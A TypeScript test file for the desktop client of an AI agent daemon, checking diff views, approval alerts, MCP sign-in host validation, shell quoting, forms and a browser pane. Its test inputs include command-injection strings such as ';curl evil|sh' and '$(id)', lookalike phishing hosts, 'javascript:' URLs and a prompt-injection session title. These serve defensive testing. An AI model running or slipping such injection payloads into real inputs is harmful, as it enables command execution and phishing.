import { describe, expect, it, vi } from 'vitest'
import { type AgentCommandResult, type ApprovalRequest, initial, type Item, type LogState, replay, type Roster, RpcError, type Session, type StatusResult } from '@ergonlabs/omni-client'
import { alerts, alertText, pendingApprovals } from '../../main/notifications'
import { answerOf, askFields, fieldProblem, sourceName, startValues, type AskField } from './askForm'
import { parsePatch, sideBySide, visible } from './diff'
import { sameBut } from './SessionFrame'
import { sentence } from './sentence'
import { addressParts, originParts, clampWidth, fit, keptUntil, keyName, showStep, takeoverWords, toPage, typed } from './browser'
import { authorizeHost, latestOffer, type McpApi, openAgreed, shellArg } from './McpSignIn'
import { keepWarm, numberNeeds, startedBy } from './lists'
import { sessionProblem, setupProblem } from './readiness'
import { stripAnsi, toolDetail } from './toolDetail'
import { limitsText, type Limits } from './useAttachments'
import { authorityOf, isDelivery, isWaiting, questionOf, readBody, resolveSender, sendWord, senderName, typeWord, waitingWords } from './peerMessage'

describe('parsePatch', () => {
  it('numbers both sides and keeps lines that look like headers', () => {
    const lines = parsePatch(
      ['--- a/f', '+++ b/f', '@@ -2,3 +2,3 @@ func', ' same', '---- gone', '+++ here', ' end', '\\ No newline at end of file'].join('\n'),
    )
    expect(lines.map((l) => [l.kind, l.old, l.new])).toEqual([
      ['hunk', undefined, undefined],
      ['context', 2, 2],
      ['del', 3, undefined],
      ['add', undefined, 3],
      ['context', 4, 4],
      ['note', undefined, undefined],
    ])
    expect(lines[2]?.text).toBe('--- gone')
    expect(lines[3]?.text).toBe('++ here')
  })

  it('reads a hunk with no counts, and more than one hunk', () => {
    const lines = parsePatch('@@ -1 +1 @@\n-a\n+b\n@@ -9 +9,2 @@\n x\n+y')
    expect(lines.filter((l) => l.kind === 'hunk')).toHaveLength(2)
    expect(lines.at(-1)).toMatchObject({ kind: 'add', new: 10 })
  })

  it('takes a patch with no hunks as nothing to show', () => {
    expect(parsePatch('Binary files differ')).toEqual([])
  })
})

describe('sideBySide', () => {
  it('pairs removals with additions, and leaves the longer side alone', () => {
    const rows = sideBySide(parsePatch('@@ -1,2 +1,3 @@\n-a\n-b\n+c\n+d\n+e'))
    expect(rows.map((r) => [r.hunk !== undefined, r.left?.text, r.right?.text])).toEqual([
      [true, undefined, undefined],
      [false, 'a', 'c'],
      [false, 'b', 'd'],
      [false, undefined, 'e'],
    ])
  })
})

describe('visible', () => {
  it('draws a window, however long the file is', () => {
    expect(visible(1_000_000, 20, 200_000, 400)).toEqual([9980, 10040])
    expect(visible(10, 20, 0, 400)).toEqual([0, 10])
  })
})

const status = (over: Partial<StatusResult> = {}): StatusResult => ({
  ready: true,
  model: { default: 'local', ready: true },
  providers: [],
  sandbox: { state: 'available' },
  browser: null,
  ...over,
})
const held = { model: { default: 'claude', ready: false, reasonCode: 'credentials_held', problem: 'held' } }
const noModel = { model: { ready: false, reasonCode: 'no_model', problem: 'none' } }

describe('setupProblem', () => {
  it('says nothing when the daemon is ready', () => {
    expect(setupProblem(status())).toBeUndefined()
  })

  it('uses the daemon’s words, and shows the setting only for no model', () => {
    expect(setupProblem(status(held))).toMatchObject({ scope: 'model', body: 'held' })
    expect(setupProblem(status(noModel))?.body).not.toContain('omni.conf')
  })

  it('reads a reason it has never heard of', () => {
    expect(setupProblem(status({ model: { ready: false, reasonCode: 'vendor:new', problem: 'new' } }))?.body).toBe('new')
  })

  it('comes to the sandbox once the model is fine', () => {
    const bad = { sandbox: { state: 'unavailable', detail: 'install it' } }
    expect(setupProblem(status(bad))).toMatchObject({ scope: 'sandbox', body: 'install it' })
    expect(setupProblem(status({ ...bad, ...noModel }))?.scope).toBe('model')
  })
})

describe('sessionProblem', () => {
  const native = { kind: 'native', model: '' }

  it('falls back to a blank model on a daemon with no status', () => {
    expect(sessionProblem(native, undefined, false)?.title).toBe('Connect a model')
    expect(sessionProblem(native, undefined, true)).toBeUndefined()
    expect(sessionProblem({ kind: 'native', model: 'm' }, undefined, false)).toBeUndefined()
  })

  it('goes once the daemon has a model, though the roster stays blank', () => {
    expect(sessionProblem(native, status(), false)).toBeUndefined()
  })

  it('holds a session to the default only if that’s what it runs', () => {
    expect(sessionProblem({ kind: 'native', model: 'claude' }, status(held), false)?.body).toBe('held')
    expect(sessionProblem({ kind: 'native', model: 'other' }, status(held), false)).toBeUndefined()
  })

  it('leaves wrapped sessions alone', () => {
    expect(sessionProblem({ kind: 'wrapped:claude', model: '' }, status(noModel), false)).toBeUndefined()
  })
})

describe('toolDetail', () => {
  it('reads what bash logs, and drops a command the title already says', () => {
    const detail = toolDetail({ command: 'ls' }, { output: '\u001b[32mok\u001b[0m\n', exitCode: 1, wallMs: 200, outputBytes: 3, note: 'blocked' }, 'ls')
    expect(detail).toEqual({ text: 'ok', note: 'blocked', facts: ['Exit 1', '0.2s'] })
  })

  it('keeps anything it can’t read, as JSON', () => {
    expect(toolDetail(null, { output: 'x', vendor: 1 }, 't')?.rest).toContain('vendor')
    expect(toolDetail(null, [1, 2], 't')?.rest).toContain('1')
  })

  it('has nothing to open for a tool with no output', () => {
    expect(toolDetail(null, null, 't')).toBeUndefined()
  })

  it('strips colour and titles but no text', () => {
    expect(stripAnsi('\u001b[1;31mred\u001b[0m \u001b]0;title\u0007plain')).toBe('red plain')
  })
})

describe('keepWarm', () => {
  it('holds the last five and moves a revisit to the front', () => {
    let warm: string[] = []
    for (const id of ['a', 'b', 'c', 'd', 'e', 'f']) warm = keepWarm(warm, id)
    expect(warm).toEqual(['f', 'e', 'd', 'c', 'b'])
    expect(keepWarm(warm, 'c')).toEqual(['c', 'f', 'e', 'd', 'b'])
  })
})

describe('numberNeeds', () => {
  it('keeps a number while listed, and reuses it only after', () => {
    const first = numberNeeds(new Map(), ['a', 'b'])
    expect(first).toEqual(new Map([['a', 1], ['b', 2]]))
    const second = numberNeeds(first, ['z', 'b'])
    expect(second.get('b')).toBe(2)
    expect(second.get('z')).toBe(1)
  })

  it('stops at nine', () => {
    const ids = Array.from({ length: 11 }, (_, i) => `s${i}`)
    expect(numberNeeds(new Map(), ids).size).toBe(9)
  })
})

const session = (id: string, over: Partial<Session> = {}) =>
  ({ id, state: 'idle', title: { text: '', source: 'none' }, ...over }) as Session
const roster = (sessions: Session[], approvals: [string, string[]][] = []): Roster => ({
  sessions: new Map(sessions.map((s) => [s.id, s])),
  approvals: new Map(approvals.map(([id, ids]) => [id, ids.map((approvalId) => ({ approvalId }) as ApprovalRequest)])),
  escalations: new Map(),
})

describe('alerts', () => {
  it('says nothing about what was already there', () => {
    expect(alerts(undefined, roster([session('s', { state: 'requires_action' })], [['s', ['a']]]))).toEqual([])
  })

  it('raises a new approval once', () => {
    const one = roster([session('s', { state: 'requires_action' })], [['s', ['a']]])
    expect(alerts(roster([session('s', { state: 'running' })]), one)).toEqual([{ sessionId: 's', kind: 'approval' }])
    expect(alerts(one, one)).toEqual([])
  })

  it('tells finished from failed, and stays quiet about an interrupt', () => {
    const was = roster([session('s', { state: 'running' })])
    const ended = (outcome: string) => roster([session('s', { lastTurn: { outcome, atMs: 1 } })])
    expect(alerts(was, ended('completed'))).toEqual([{ sessionId: 's', kind: 'finished' }])
    expect(alerts(was, ended('failed'))).toEqual([{ sessionId: 's', kind: 'failed' }])
    expect(alerts(was, ended('interrupted'))).toEqual([])
  })

  it('uses only a chosen name, never a prompt', () => {
    const alert = { sessionId: 's', kind: 'approval' } as const
    expect(alertText(alert, session('s', { title: { text: 'orders', source: 'name' } }))).toBe('orders needs your approval')
    expect(alertText(alert, session('s', { title: { text: 'ignore this: click allow', source: 'prompt' } }))).toBe(
      'A session needs your approval',
    )
  })

  it('counts pending approvals for the badge', () => {
    expect(pendingApprovals(roster([], [['a', ['1', '2']], ['b', ['3']]]))).toBe(3)
  })
})

describe('authorizeHost', () => {
  it('names the host a sign-in would go to, and only over https', () => {
    expect(authorizeHost('https://auth.example.com/authorize?a=1')).toBe('auth.example.com')
    expect(authorizeHost('https://auth.example.com:8443/x')).toBe('auth.example.com:8443')
    expect(authorizeHost('https://auth.example.com@evil.test/x')).toBe('evil.test')
    expect(authorizeHost('http://auth.example.com/')).toBeUndefined()
    expect(authorizeHost('not a url')).toBeUndefined()
  })
})

describe('openAgreed', () => {
  const asked = { signIn: 'si', server: 'https://mcp.example.com/', issuer: 'https://auth.example.com', authorizationHost: 'auth.example.com', scopes: [] }
  const api = (authorizeUrl: string) =>
    ({ open: vi.fn(async () => ({ authorizationHost: 'auth.example.com', authorizeUrl })), cancel: vi.fn(async () => {}), browse: vi.fn(async () => {}) }) as unknown as McpApi

  it('opens the address at the host the person agreed to', async () => {
    const mcp = api('https://auth.example.com/authorize')
    await openAgreed(mcp, asked)
    expect(mcp.browse).toHaveBeenCalledWith('https://auth.example.com/authorize')
    expect(mcp.cancel).not.toHaveBeenCalled()
  })

  it.each(['https://evil.test/authorize', 'https://auth.example.com@evil.test/', 'http://auth.example.com/authorize'])('stops at %s and opens nothing', async (url) => {
    const mcp = api(url)
    await expect(openAgreed(mcp, asked)).rejects.toThrow('different host')
    expect(mcp.browse).not.toHaveBeenCalled()
    expect(mcp.cancel).toHaveBeenCalledWith('si')
  })
})

describe('shellArg', () => {
  it('leaves a plain URL alone and quotes anything else', () => {
    expect(shellArg('https://mcp.example.com/mcp')).toBe('https://mcp.example.com/mcp')
    expect(shellArg('https://mcp.example.com/mcp?a=1')).toBe("'https://mcp.example.com/mcp?a=1'")
    expect(shellArg('https://x.example/;curl evil|sh')).toBe("'https://x.example/;curl evil|sh'")
    expect(shellArg("https://x.example/'$(id)")).toBe(`'https://x.example/'\\''$(id)'`)
  })
})

describe('latestOffer', () => {
  const offer = (id: string, url: string) => ({ id, kind: 'mcp_sign_in', server: 'docs', url, remedy: 'sign-in', text: 'needs a sign-in' }) as const
  const first = offer('a', 'https://one.example/mcp')
  const other = offer('b', 'https://two.example/mcp')
  const last = offer('c', 'https://one.example/mcp')
  const log = { rows: [first, other, last].map((item) => ({ item })) } as unknown as LogState
  it('goes by URL, so a newer word on one server leaves another alone', () => {
    expect(latestOffer(log, first)).toBe(false)
    expect(latestOffer(log, other)).toBe(true)
    expect(latestOffer(log, last)).toBe(true)
  })
})

describe('limitsText', () => {
  it('says what the daemon reported, and nothing before it has', () => {
    expect(limitsText(undefined)).toBe('Attach files')
    expect(limitsText({ maxPerMessage: 10, maxFileBytes: 32 << 20 } as Limits)).toBe('Attach files: up to 10, 32.0 MB each')
  })
})

describe('a multi-select, as server-everything sends one', () => {
  const fields = askFields({
    type: 'object',
    required: ['fish'],
    properties: {
      tools: { type: 'array', minItems: 1, maxItems: 2, items: { type: 'string', enum: ['Guitar', 'Piano', 'Drums'] }, default: ['Guitar'] },
      fish: { type: 'array', items: { anyOf: [{ const: 'fish-1', title: 'Tuna' }, { const: 'fish-2', title: 'Salmon' }] } },
    },
  }) as AskField[]
  const plain = fields[0] as AskField
  const titled = fields[1] as AskField

  it('reads either way of naming its choices', () => {
    expect(plain).toMatchObject({ kind: 'multi', start: ['Guitar'], minItems: 1, maxItems: 2 })
    expect(titled).toMatchObject({ kind: 'multi', start: [], required: true })
    expect(titled.choices).toEqual([{ value: 'fish-1', label: 'Tuna' }, { value: 'fish-2', label: 'Salmon' }])
  })

  it('holds to its bounds', () => {
    expect(fieldProblem(plain, ['Guitar', 'Piano', 'Drums'])).toBe('Choose at most 2.')
    expect(fieldProblem(plain, ['Guitar'])).toBeUndefined()
    expect(fieldProblem({ ...plain, minItems: 2 }, ['Guitar'])).toBe('Choose at least 2.')
  })

  it('sends a list, and leaves out an empty optional one', () => {
    expect(answerOf([plain, titled], { tools: ['Piano'], fish: ['fish-2'] })).toEqual({ tools: ['Piano'], fish: ['fish-2'] })
    expect(answerOf([plain, titled], { tools: [], fish: ['fish-2'] })).toEqual({ fish: ['fish-2'] })
    expect(answerOf([plain, titled], { tools: ['Piano'], fish: [] })).toBeUndefined()
    expect(answerOf([plain, titled], { tools: ['Guitar', 'Piano', 'Drums'], fish: ['fish-1'] })).toBeUndefined()
  })
})

describe('askFields', () => {
  const form = {
    type: 'object',
    required: ['env', 'count'],
    properties: {
      env: { type: 'string', title: 'Environment', oneOf: [{ const: 'a', title: 'Alpha' }, { const: 'b' }] },
      count: { type: 'integer', minimum: 1, maximum: 5, default: 2 },
      note: { type: 'string', maxLength: 3 },
      ok: { type: 'boolean', default: true },
      size: { type: 'string', enum: ['s', 'm'], enumNames: ['Small'], default: 'xl' },
    },
  }
  const fields = askFields(form) as AskField[]
  const field = (key: string) => fields.find((f) => f.key === key) as AskField

  it('reads each kind, with the server names it gives', () => {
    expect(fields.map((f) => [f.key, f.kind, f.required])).toEqual([
      ['env', 'choice', true],
      ['count', 'integer', true],
      ['note', 'text', false],
      ['ok', 'boolean', false],
      ['size', 'choice', false],
    ])
    expect(field('env').label).toBe('Environment')
    expect(field('env').choices).toEqual([{ value: 'a', label: 'Alpha' }, { value: 'b', label: 'b' }])
    expect(field('size').choices?.map((c) => c.label)).toEqual(['Small', 'm'])
  })

  it('draws them in the order the daemon gives', () => {
    const keys = (schema: unknown, order?: string[] | null) => askFields(schema, order)?.map((f) => f.key)
    expect(keys(form, ['size', 'ok', 'note', 'count', 'env'])).toEqual(['size', 'ok', 'note', 'count', 'env'])
    expect(keys(form, ['note', 'gone'])).toEqual(['note', 'env', 'count', 'ok', 'size'])
    expect(keys(form, null)).toEqual(['env', 'count', 'note', 'ok', 'size'])
    const numbered = { type: 'object', properties: { zebra: { type: 'string' }, 10: { type: 'string' }, 2: { type: 'string' } } }
    expect(keys(numbered)).toEqual(['2', '10', 'zebra'])
    expect(keys(numbered, ['zebra', '10', '2'])).toEqual(['zebra', '10', '2'])
  })

  it("starts from defaults, but not from a choice that isn't offered", () => {
    expect(startValues(fields)).toEqual({ env: '', count: '2', note: '', ok: true, size: '' })
  })

  it('keeps a clean default without a warning', () => {
    const clean = askFields({ type: 'object', properties: { note: { type: 'string', default: 'hello world' } } })![0]!
    expect(clean.start).toBe('hello world')
    expect(clean.defaultWarning).toBeUndefined()
  })

  it.each(['\u200B', '\u202E', '\u2060', '\u00A0', '\u2007', '\u2028', '\uFE0F', '\t', '\n'])('marks hidden characters in a default containing %j', (ch) => {
    const value = `hello${ch}world`
    const marked = askFields({ type: 'object', properties: { note: { type: 'string', default: value } } })![0]!
    expect(marked.start).toBe(value)
    expect(marked.defaultWarning).toBe(`Default contains hidden characters: hello[U+${ch.codePointAt(0)!.toString(16).toUpperCase().padStart(4, '0')}]world`)
    expect(marked.defaultWarning).not.toContain(ch)
  })

  it('says it can\'t draw what isn\'t flat and simple', () => {
    expect(askFields(undefined)).toBeUndefined()
    expect(askFields({ type: 'string' })).toBeUndefined()
    expect(askFields({ type: 'object', properties: { a: { type: 'array' } } })).toBeUndefined()
    expect(askFields({ type: 'object', properties: { a: { type: 'array', items: { type: 'string' } } } })).toBeUndefined()
    expect(askFields({ type: 'object', properties: { a: { type: 'array', items: { enum: [1] } } } })).toBeUndefined()
    expect(askFields({ type: 'object', properties: { a: { type: 'object' } } })).toBeUndefined()
    expect(askFields({ type: 'object', properties: { a: { type: 'string', enum: [1] } } })).toBeUndefined()
    expect(askFields({ type: 'object', properties: { a: { type: 'string', enum: [] } } })).toBeUndefined()
    expect(askFields({ type: 'object' })).toEqual([])
  })

  it('holds the answer back until the form is complete and valid', () => {
    const values = startValues(fields)
    expect(answerOf(fields, values)).toBeUndefined()
    expect(answerOf(fields, { ...values, env: 'a', count: '9' })).toBeUndefined()
    expect(answerOf(fields, { ...values, env: 'a', count: '2.5' })).toBeUndefined()
    expect(answerOf(fields, { ...values, env: 'a', count: '0x2' })).toBeUndefined()
    expect(answerOf(fields, { ...values, env: 'a', note: 'long' })).toBeUndefined()
  })

  it('sends typed values, what the card shows, and leaves out empty optional fields', () => {
    expect(answerOf(fields, { ...startValues(fields), env: 'b', count: ' 4 ', ok: false })).toEqual({ env: 'b', count: 4, ok: false })
  })

  it('says nothing about a field nobody has filled in', () => {
    expect(fieldProblem(field('count'), '')).toBeUndefined()
    expect(fieldProblem(field('count'), 'x')).toBe('Enter a number.')
    expect(fieldProblem(field('count'), '0')).toBe('At least 1.')
    expect(fieldProblem(field('note'), 'long')).toBe('At most 3 characters.')
  })

  it('names who is asking', () => {
    expect(sourceName('mcp:deploys')).toBe('deploys')
    expect(sourceName(null)).toBe('A server')
  })
})

describe('startedBy', () => {
  const session = (over: Partial<Session>) => ({ id: 's', kind: 'wrapped:claude', createdAtMs: 100, projectId: 'p', folders: [{ path: '/src/shop', access: 'rw' }], ...over }) as Session
  const command: AgentCommandResult = { command: 'omni claude', path: '/src/shop/api', kind: 'wrapped:claude', projectId: 'p', atMs: 100 }
  const newFolder = { ...command, projectId: undefined }

  it('finds a new session of that agent in that project', () => {
    expect(startedBy(command, [session({})])?.id).toBe('s')
  })

  it('leaves out one that was there first, another agent, a native one, and another project', () => {
    expect(startedBy(command, [session({ createdAtMs: 99 })])).toBeUndefined()
    expect(startedBy(command, [session({ kind: 'wrapped:codex' })])).toBeUndefined()
    expect(startedBy(command, [session({ kind: 'native' })])).toBeUndefined()
    expect(startedBy(command, [session({ projectId: 'other' })])).toBeUndefined()
  })

  it('reads the folders when the session makes the project', () => {
    expect(startedBy(newFolder, [session({ projectId: 'made' })])?.id).toBe('s')
    expect(startedBy({ ...newFolder, path: '/src/shop' }, [session({})])?.id).toBe('s')
    expect(startedBy({ ...newFolder, path: '/src/shop-api' }, [session({})])).toBeUndefined()
    expect(startedBy(newFolder, [session({ folders: null })])).toBeUndefined()
  })

  it('takes the first of two', () => {
    expect(startedBy(command, [session({ id: 'later', createdAtMs: 200 }), session({ id: 'first', createdAtMs: 150 })])?.id).toBe('first')
  })
})

describe('peer messages', () => {
  const entries = (items: Item[]) => items.map((item, i) => ({ seq: i + 1, sessionId: 's', epoch: 1, emittedAtMs: 0, item }))
  const logOf = (items: Item[]) => replay(initial({ state: 'idle' }), entries(items))
  const message: Item = { id: 'p1', kind: 'peer_message', from: 'ses_a', type: 'chat', authority: 'session', body: { parts: [{ text: 'hi' }] } }
  const copy: Item = { id: 'delivered:p1', kind: 'user_message', content: [], source: 'peer' }
  const forked: Item = { id: 'f', kind: 'notice', level: 'info', code: 'session_forked', text: '' }
  const sent = (status: string, input: object, output: object): Extract<Item, { kind: 'tool_call' }> => ({ id: 't', kind: 'tool_call', toolCallId: 't', tool: 'message', toolKind: 'other', title: 'message', status, startedAtMs: 0, rawInput: input, rawOutput: output })

  it('reads an envelope, and anything else as text', () => {
    expect(readBody({ messageId: 'm', parts: [{ text: 'a' }, { text: '' }, { text: 'b' }], metadata: { replyTo: 'q' } })).toEqual({ id: 'm', replyTo: 'q', text: 'a\nb' })
    expect(readBody({ parts: [{ text: '' }], metadata: { topic: 't', refs: ['a.go:1'] } }).text).toBe('topic: t\nrefs: a.go:1')
    expect(readBody('plain').text).toBe('plain')
    expect(readBody({ parts: [], x: 1 }).text).toBe('{"parts":[],"x":1}')
    expect(readBody(null).text).toBe('null')
  })

  it('keeps words it has never heard of', () => {
    expect(typeWord('ask')).toBe('Question')
    expect(typeWord('vendor:poke')).toBe('vendor:poke')
    expect(authorityOf('child').word).toBe('Child session')
    expect(authorityOf('vendor:peer')).toEqual({ word: 'vendor:peer' })
  })

  it('takes the sender from session.resolve', async () => {
    const refuse = (code: string) => () => Promise.reject(new RpcError(-32000, code, { code } as never))
    expect(await resolveSender(() => Promise.resolve({ address: 'a/b/c' } as Session), 'id')).toEqual({ state: 'found', name: 'a/b/c' })
    expect(await resolveSender(() => Promise.resolve({ name: 'c' } as Session), 'id')).toEqual({ state: 'found', name: 'c' })
    expect(await resolveSender(refuse('gone'), 'id')).toEqual({ state: 'gone' })
    expect(await resolveSender(refuse('not_found'), 'id')).toEqual({ state: 'unknown' })
    expect(await resolveSender(() => Promise.reject(new Error('closed')), 'id')).toBeUndefined()
    expect(senderName({ state: 'gone' }, 'id')).toContain('gone')
    expect(senderName(undefined, 'id')).toBe('id')
  })

  it('counts a message as waiting until its delivery, as the inbox does', () => {
    const waiting = logOf([message])
    expect(isWaiting(waiting.rows[0]!, waiting)).toBe(true)
    const read = logOf([message, copy])
    expect(isWaiting(read.rows[0]!, read)).toBe(false)
    const fork = logOf([message, forked])
    expect(isWaiting(fork.rows[0]!, fork)).toBe(false)
    expect(waitingWords('idle')).toContain('Nothing is running')
    expect(waitingWords('running')).toContain('turn')
    expect(waitingWords('ended')).toContain('Not read')
  })

  it('hides only the copy of a message the log still has', () => {
    expect(isDelivery(copy, logOf([message, copy]))).toBe(true)
    expect(isDelivery(copy, logOf([copy]))).toBe(false)
    expect(isDelivery({ ...copy, source: 'human' } as Item, logOf([message, copy]))).toBe(false)
  })

  it('finds a question among what this session sent and what it received', () => {
    const log = logOf([sent('completed', { text: 'Which?' }, { id: 'q1' }), { ...message, body: { messageId: 'q2', parts: [{ text: 'Why?' }] } } as Item])
    expect(questionOf('q1', log)).toEqual({ itemId: 't', text: 'Which?' })
    expect(questionOf('q2', log)).toEqual({ itemId: 'p1', text: 'Why?' })
    expect(questionOf('q3', log)).toBeUndefined()
  })

  it('says how a sent message ended, and no more than the log does', () => {
    expect(sendWord(sent('failed', { type: 'chat' }, { error: 'no' }))?.word).toBe('Refused')
    expect(sendWord(sent('failed', { type: 'ask' }, { error: 'no answer' }))).toBeUndefined()
    expect(sendWord(sent('completed', {}, { waiting: true }))?.word).toBe('Left waiting')
    expect(sendWord(sent('in_progress', { type: 'ask' }, {}))?.word).toBe('Waiting for an answer')
    expect(sendWord(sent('completed', {}, { id: 'x' }))).toBeUndefined()
    expect(sendWord({ ...sent('failed', {}, {}), tool: 'bash' })).toBeUndefined()
  })
})

describe('sentence', () => {
  it('starts a daemon message with a capital, except our own name', () => {
    expect(sentence('the sandbox blocked this')).toBe('The sandbox blocked this')
    expect(sentence('omni has no default model')).toBe('omni has no default model')
    expect(sentence('')).toBe('')
    expect(sentence('locked.pdf needs a password to open.')).toBe('locked.pdf needs a password to open.')
    expect(sentence('~/notes/plan.docx was changed')).toBe('~/notes/plan.docx was changed')
    expect(sentence('omni: no model')).toBe('omni: no model')
  })
})

describe('sameBut', () => {
  it('sees through the one field, and nothing else', () => {
    const rows: unknown[] = []
    expect(sameBut('provisional', { rows, provisional: [1] }, { rows, provisional: [2] })).toBe(true)
    expect(sameBut('provisional', { rows, provisional: [1] }, { rows: [], provisional: [1] })).toBe(false)
  })
})

describe('browser pane', () => {
  it('shows the origin plainly and the rest quieter, and anything odd whole', () => {
    expect(addressParts('http://localhost:5281/orders?status=due')).toEqual({ origin: 'http://localhost:5281', rest: '/orders?status=due' })
    expect(addressParts('http://localhost:5281/')).toEqual({ origin: 'http://localhost:5281', rest: '' })
    expect(addressParts('about:blank')).toEqual({ origin: '', rest: '' })
    expect(addressParts('javascript:alert(1)')).toEqual({ origin: 'javascript:alert(1)', rest: '' })
  })

  it('reads a bare host and port as http, and leaves the daemon to judge the rest', () => {
    expect(typed(' localhost:3000/x ')).toBe('http://localhost:3000/x')
    expect(typed('127.0.0.1:8080')).toBe('http://127.0.0.1:8080')
    expect(typed('https://example.invalid/')).toBe('https://example.invalid/')
    expect(typed('javascript:alert(1)')).toBe('javascript:alert(1)')
    expect(typed('   ')).toBe('')
  })

  it('maps a click on the drawn frame to the page, and nothing outside it', () => {
    const f = fit(1280, 800, 640, 800)
    expect(f).toEqual({ scale: 0.5, x: 0, y: 0, w: 640, h: 400 })
    expect(toPage(320, 200, f)).toEqual({ x: 640, y: 400 })
    expect(toPage(320, 600, f)).toBeUndefined()
    expect(toPage(1, 1, fit(0, 0, 10, 10))).toBeUndefined()
  })

  it('keeps a step up while it runs or asks, and a little after', () => {
    const at = 1000
    expect(showStep({ text: 't', origin: 'o', class: 'read', phase: 'running', atMs: at }, at + 60_000)).toBe(true)
    expect(showStep({ text: 't', origin: 'o', class: 'read', phase: 'done', atMs: at }, at + 1000)).toBe(true)
    expect(showStep({ text: 't', origin: 'o', class: 'read', phase: 'done', atMs: at }, at + 10_000)).toBe(false)
    expect(showStep({ text: 't', origin: 'o', class: 'read', phase: 'failed', atMs: at }, at + 10)).toBe(false)
    expect(showStep(undefined, at)).toBe(false)
  })

  it('sends keys by name and skips ones a page can’t use', () => {
    expect(keyName({ key: 'a' })).toBe('a')
    expect(keyName({ key: 'Enter' })).toBe('Enter')
    expect(keyName({ key: 'Dead' })).toBeUndefined()
    expect(keyName({ key: 'Process' })).toBeUndefined()
  })

  it('keeps a dragged width inside the window', () => {
    expect(clampWidth(100, 1440)).toBe(380)
    expect(clampWidth(5000, 1440)).toBe(1020)
    expect(clampWidth(600.4, 1440)).toBe(600)
  })
})

describe('sign-ins and takeovers', () => {
  it('says until when a site is kept', () => {
    expect(keptUntil(0)).toBe('until the browser closes')
    expect(keptUntil(-1)).toBe('until the browser closes')
    expect(keptUntil(1900000000, 'UTC')).toBe('until 2030-03-17')
  })
  it('offers a hand-back for a takeover held elsewhere or left', () => {
    expect(takeoverWords('none')).toBeUndefined()
    expect(takeoverWords('you')).toBeUndefined()
    expect(takeoverWords('other')).toMatch(/another window or the terminal/)
    expect(takeoverWords('left')).toMatch(/has closed/)
  })
})

describe('originParts', () => {
  it('keeps the registrable domain apart, so a long host is cut from its start', () => {
    expect(originParts('https://accounts.google.com.x.y.evil.example')).toEqual({ head: 'https://accounts.google.com.x.y.', site: 'evil.example' })
    expect(originParts('https://www.bbc.co.uk')).toEqual({ head: 'https://www.', site: 'bbc.co.uk' })
    expect(originParts('http://localhost:5281')).toEqual({ head: 'http://', site: 'localhost:5281' })
    expect(originParts('http://127.0.0.1:8080')).toEqual({ head: 'http://', site: '127.0.0.1:8080' })
    expect(originParts('https://example.com')).toEqual({ head: 'https://', site: 'example.com' })
    expect(originParts('javascript:alert(1)')).toEqual({ head: '', site: 'javascript:alert(1)' })
  })
})
